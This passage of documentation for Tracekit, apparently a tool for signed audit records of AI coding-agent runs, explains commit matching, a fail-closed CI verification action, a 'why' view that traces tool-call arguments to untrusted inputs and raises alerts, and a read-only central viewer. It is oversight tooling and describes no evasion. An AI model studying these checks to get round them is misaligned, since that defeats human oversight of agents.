Each summary ends with a collapsed `<details>` block naming the agent, assurance level, full run ID, the reviewer's
offline verify command (`tracekit verify <bundle> --trust <the base branch's trust.json>`), and the author's separate
export and trust commands (`tracekit export --v2` / `tracekit signer trust`).

- **Match a run to a PR (`--commits`)**: instead of naming a run ID, pass `--commits <SHA>[,...]` or a local two-dot
  git range `--commits origin/main..HEAD` (no network; three-dot `...` ranges are rejected because symmetric difference
  includes base-branch commits). To feed commit SHAs from an open GitHub PR without giving Tracekit network access, run
  `gh` in your shell and pass its output to `--commits`:
  `tracekit proof --commits "$(gh pr view 42 --json commits --jq '[.commits[].oid] | join(",")')"`. Tracekit verifies
  up to the 50 newest eligible runs first (an open run is scanned too; a packet is refused for it unless `--open`),
  refuses if any scanned run fails verification (naming every failed run so you can inspect it with `tracekit proof --run <id>`), and matches
  succeeded `git commit` calls whose opened outputs (retained `tool.result` values such as `content_capture: full`, or
  opened gateway/transcript request `tool_result` blocks) contain git's `[<branch> <sha>]` line prefix-matching a target
  commit (at least 7 hex chars). Because the commit SHA comes from the run's own command output rather than checking the
  repository, the match is labelled as named in that run's own `git commit` output (not checked against the repository)
  in both `<summary>` and `<details>`. Matching fails closed: `1` match prints that run's summary, lists any unmatched
  PR commits in `<details>`, and prints skipped open, capped, uncovered, or unreadable-vault counts to stderr; `>1`
  matches exit `2` with the matched run IDs and a ready-to-run `--run ... --run ...` command rather than guessing; `0`
  matches (for example after a manual commit, rebase, squash, `git commit -q`, `bash -c "git commit ..."`, cherry-pick,
  revert, or a run with hashed-only tool results) link every run one of whose hook-reported workspace looks saw the PR's
  base commit or a commit of its range (the look's signed `head`) and that wrote a PR file (the link is **strong** and
  the card says it was made by position). A run at those commits that wrote none of the PR's files is listed on stderr,
  never added; `--run` includes it. A run that only touched a same-named file elsewhere is not linked: the command exits
  `2` without guessing and lists up to 3 of those. A run whose looks say no `head` (only the hooks of Claude Code,
  Codex, Cursor, Gemini CLI, OpenCode, Kilo Code and Copilot CLI record it today) is placed only by the commit its own
  `git commit` output names. A run whose looks carry a `head` must be placed this way, whatever its output names.
  Because commit matching reads retained content from the dev signer's content vault, `--config` and `--data-dir`
  require explicit `--run` IDs.

- **Review before posting (`gh`)**: `tracekit proof` has no GitHub client and makes no network requests. Every agent-
  or person-written string (prompt, agent name, commands, paths, finding details) is rendered inside a code span,
  your own home-directory prefix becomes `~` when it has two or more path parts and is not a shared temp directory
  (including alternate drive, slash, Git Bash, WSL, and escaped-space spellings of your own home; every other path
  prints as recorded), workspace paths pass through `privacy.redact_text`, and `TK-X205` drops tool stdout quotes.
  Because a PR comment is public and the **Asked** line carries the prompt, write the output to a file, read it first,
  then post it with `gh`:

  ```bash
  tracekit proof --run <run_id> --out run.tkb > proof.md
  # read proof.md to check nothing private appears
  gh pr comment <PR_NUMBER> --body-file proof.md
  ```

- **Verify the bundle and post/update the PR summary in CI (`action.yml`)**: `.tkb` bundles intentionally contain signed
  records and salted commitments only — never vaulted plaintext prompts, commands or paths. Commit your signer's
  `trust.json` on the base branch (say `.tracekit/trust.json`) and verify the PR's exported `.tkb` with Tracekit's
  GitHub Action (`action.yml`, which reads `trust`, `key`, and `witness` from the PR's base commit so the PR cannot
  replace them). To have CI also maintain a single `github-actions[bot]` comment (`<!-- tracekit-proof-ci -->`) with the
  verdict and your human-reviewed `proof.md`, opt in with `comment: "true"`, `summary:`, `artifact-name:`, and
  `github-token:`:

  ```yaml
  name: Verify Tracekit bundle
  on:
    pull_request:
  permissions:
    contents: read
  jobs:
    verify-proof:
      runs-on: ubuntu-latest
      permissions:
        contents: read
        pull-requests: write
      steps:
        - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1 # v7.0.1
        - name: Verify run bundle and update PR comment
          uses: Cygnux-Labs/Tracekit@<release-tag-or-sha>   # a release that includes comment: (or its commit SHA), not main
          with:
            bundle: .tracekit/run.tkb
            trust: .tracekit/trust.json
            summary: .tracekit/proof.md       # optional: human-reviewed output of `tracekit proof`
            comment: "true"                   # opt-in; defaults to "false"
            artifact-name: tracekit-proof-bundle
            github-token: ${{ secrets.GITHUB_TOKEN }}
        - name: Attach bundle artifact for offline verification
          if: always()
          uses: actions/upload-artifact@cf430e030ddbb5b0abf93d22962f4752f3646cd9 # v7.0.2
          with:
            name: tracekit-proof-bundle
            path: .tracekit/run.tkb
  ```

  - **Fail-closed verification**: `tracekit verify` runs first. When verification fails (bad signature, tampered chain,
    untrusted or missing anchor, or `--strict` warnings), CI updates its own comment to a **FAILED** verdict (including
    the PR head's short commit SHA) with the bounded failure reason inside a dynamically fenced code block,
    **withholds** the unverified `summary`, and exits non-zero so the check fails closed. When verification passes, the
    comment records the verified head short SHA and keeps `proof.md`'s own `"an author-side summary, not evidence"`
    line at the top of the posted summary; a summary whose first line isn't that lead gets it added above.
  - **Self-owned comment upsert**: `action.yml` uses `gh api --paginate --slurp` (no extra dependencies; `--slurp`
    needs a recent `gh` CLI, which is preinstalled on GitHub-hosted runners) and only patches a comment authored by
    `github-actions[bot]` whose first line is `<!-- tracekit-proof-ci -->`; human comments (including manually posted
    `<!-- tracekit-proof -->` comments) are never edited.
  - **Minimal permissions & fork PRs**: trigger strictly on `pull_request` — never `pull_request_target` checking out
    untrusted PR head code. If `gh api` returns `403` (either on a fork PR where GitHub gives `GITHUB_TOKEN` read-only
    permissions, or on a same-repo PR whose job is missing `pull-requests: write`), the action logs a `::notice::`
    naming both causes while `tracekit verify`'s pass/fail exit code and artifact upload still run unchanged.
  - **Public artifacts vs. private files**: only commit or upload human-reviewed public artifacts — the exported `.tkb`
    bundle, the verifier's JSON report, and the author-reviewed `proof.md` (read it first because **Asked** carries the
    prompt). Never commit or upload signer private keys (`*.key`), raw signer data directories/stores, content vaults,
    unredacted transcripts, or tokens.

- **Proof mode (`proof-packet`, `proof-commits`, `fail-on`)**: instead of posting the author's summary, the Action can
  verify a packet written by `tracekit proof --packet-out` and post the card CI recomputed from it (`bundle` is then not
  needed). It uses the same `trust` read from the base commit and the same comment (`<!-- tracekit-proof-ci -->`) and
  fork-token handling, writes the card to the step summary, uploads `tracekit-proof-junit` and fails the job per
  `fail-on`. See the [proof page](proof.md#the-github-action).

- **Evidence labels, redacted calls and no-vault runs**: the Markdown comment is **an author-side summary, not
  evidence** (stated on the opening line); reviewers verify the `.tkb` bundle against the base branch's `trust.json`
  (a card CI recomputed from a packet says what CI verified instead).
  `workspace.effect` file changes are labelled **hook-reported** (`source: hook`, not independently verified against
  disk). Retained content is read only with `--dev` while the dev signer runs; `--config` and `--data-dir` read the
  store alone (no content vault). Without retained content (or with `TRACEKIT_DEV_CONTENT=0`), commands and file paths
  degrade to signed counts only and **Said against did** reports `Could not check claims (no retained content).`
  instead of claiming no contradiction. Calls whose arguments were redacted by the signer (commitment not opened) are
  classified from the signer's redacted copy and marked `redacted`; while a redacted call exists, **Checks** never
  claims `none ran` or `last …`. Its limits are in [limits](limits.md#viewer).

## Why

The viewer is also the UI of [`tracekit why`](why.md): with why logs it investigates them on the same page, so one run
is both signed evidence and a causal log.

```bash
tracekit view --dev --why runs --allow-program myapp.agents:SYSTEM   # the dev signer's runs with their why logs
tracekit view --why runs --allow-program myapp.agents:SYSTEM         # the same page on why logs alone, no signer store
```

`--why DIR` names the why logs (default: `why/` in the signer's data dir, where the signer-backed why runtime writes
them, when it exists). Without `--dev`, `--config` or `--data-dir` it shows the why logs alone. A tool call's why event cites the signed record it produced (`tracekit: {run_id, run_seq}`);
that citation joins the two.

- **Detail · where the arguments came from**: from the signed `provenance` of the call's decision (labelled
  `signed · observed`): each argument whose value only untrusted content brought into the run, its kind and the record
  that brought it (click to select it), never the value; `unavailable (signer restarted)` or `truncated` when the
  signer's index could not say. With a why log of the run, also the why analysis of each value: the task, a trusted
  input or result, an untrusted input or result, or written by the model.
- **Detail · WHY** (the detail's second view, for the selected call): the verdict sentence, **how it got here** (the
  observed path through agents, model calls and messages, from each of the 20 nearest untrusted inputs), **candidate causes** with their
  status (primary cause, contributing, confirmed, joint, inconclusive, no effect seen, ruled out, not tested), effect,
  95% interval and with → without rates, and **FIND THE CAUSE** / **RUN TEST**.
- **Views** (a run's page, keys `1` to `7`; the tape's **WHY LOG EVENTS**; the **INFLUENCE** page): **OVERVIEW**,
  **WHY** and the why log's **TIMELINE** (as below), **GRAPH**, the run's data flow (observed edges; tested causes
  in red; inferred links and ruled-out tests hidden until ticked; click a node for what it came from and led to),
  **AGENTS** (the channels used, the influence matrix, the critical path), **INFLUENCE** (across runs: what led to each
  risky call, graded exact, measured or seen, then each kind of content and the tools called after it, with tested
  effects). **DESK** shows every panel at once.
- **Alerts**: the why alerts (a sensitive call using a value only untrusted content supplied, a call downstream of
  untrusted input, evidence alerts) join the alert panel labelled `WHY`; signed records' alerts are labelled `SIGNED`. A call the signer blocked is one alert, the `SIGNED` BLOCKED one: its
  why import's "was blocked by Tracekit policy" alert is left out of the panel (`/api/why/workspace`) while that signed
  record is on the page's live view; a why log with no signed record keeps its own.

FIND THE CAUSE and RUN TEST replay the run, so they run only for the programs passed with `--allow-program` (the run
names its program; replay imports it). Otherwise the panel shows the `tracekit why` command to run instead. New runs
and new alerts arrive over the page's event stream as they are recorded.

The why API is served by the viewer, on its session and checklist: `GET /api/why/workspace`, `GET /api/why/runs/<id>`,
`POST /api/why/runs/<id>/tests` and `/attribute` (the token, a same-origin JSON body) and `POST /v1/ingest` (a
Bearer token only: an `--ingest-token`, which reads nothing, else the token; [why.md](why.md#server-and-api)). Why logs belong to no tenant, so only the printed token
sees them, never an OIDC session.

## Central viewer

`tracekit view` with a `view.logs` section reads every log of a central deployment
([deploy-kubernetes.md](deploy-kubernetes.md)) and serves its runs to auditors, approvers and operators, read-only.

```yaml
data_dir: /tmp                        # the viewer's own; never a signer's
view:
  logs: [log-0.dsn, log-1.dsn]        # one DSN file per log (its schema), for a role holding READ_GRANTS only
  oidc: {issuer: corp, client_id: tracekit-viewer, redirect_uri: https://view.corp.example/callback,
         roles: {auditor: ["group:corp/auditors"], approver: ["group:corp/approvers"],
                 operator-admin: ["group:corp/sre"]}}
```

```bash
tracekit view --config viewer.yaml --host 0.0.0.0 --tls-cert tls.crt --tls-key tls.key
```

Each DSN's role holds `tracekit.storage.postgres.READ_GRANTS` (SELECT only), so the viewer can't write a log even by
mistake. Each log's verdicts pin the log vkey that log's store holds (or `--log-vkey`, for every log). To have Slack,
Discord and email notices link to this viewer instead of `127.0.0.1`, set `notices.view_url` in `signer.yaml`
([notices](notices.md#the-links)).

### Who sees what

| Session | Runs | Approvals |
|---|---|---|
| auditor (OIDC, the issuer's tenant claim) | its tenant's, read-only | none |
| approver (OIDC, the tenant claim) | its tenant's, read-only | its tenant's, with `view.signer` ([approvals.md](approvals.md#web-approvals-and-passkeys)) |
| operator-admin (OIDC) | every tenant's, read-only | none |
| the printed token | every tenant's, read-only | none |

The tenant is enforced in every query the viewer makes (a `tenant = …` condition taken from an auditor's or approver's
session, never from the request), not only on the page: a session of tenant A gets no run of tenant B from a list, a
search, a run's page or a bundle download, even with B's run id. Its only write path is the approval pages.

### Pages and API

`/runs` lists the runs, log by log, newest first, and searches them. Every request is a `GET`:

| Path | Answers |
|---|---|
| `/api/runs?run&agent&tenant&since&until&verdict&gaps&denies&approvals&limit&after` | `{runs, next}`: at most `limit` (50) runs, each with its log, tenant, agent, first and last event time, record count, gaps, denies, approvals and verdict; `next` is the `after` of the next page. `since`/`until` are RFC 3339 UTC times; `verdict` is `verified`, `failed` or `pending`; `gaps=1`, `denies=1` and `approvals=1` keep runs that have one; `tenant` narrows an operator-admin's list. One search query per log per page, plus a reader of each log with matching runs (it reads that log's index). |
| `/api/run?log&tenant&run&from` | the run's verdict with verify.v2's full report and, only when it verified, 500 of its records from the `from`th, with `next`; each request checks the run again, two at once at most: past that it is answered 503 with `Retry-After` |
| `/api/bundle?log&tenant&run` | the run's `.tkb` bundle; it shares `/api/run`'s limit, two at once |

A run's verdict is what `tracekit verify` gives the bundle the viewer exports from the store; a run whose last record no
checkpoint covers yet is `pending`, and a run that fails shows its failure report and none of its records. Every verdict
carries the label **"operator-side view — re-verify with the signed release for evidence"**: the viewer runs on the
operator's side, so its verdict is not evidence. An auditor downloads the bundle and checks it with `tracekit verify`
from the signed release, against keys and witnesses they pinned themselves ([auditor-guide.md](auditor-guide.md)).

The page and API pass the browser surface's checklist ([security-checklist.md](security-checklist.md)): strict CSP
with a fresh nonce, every value shown as text, `HttpOnly; SameSite=Strict` session cookies, and HTTPS off loopback.
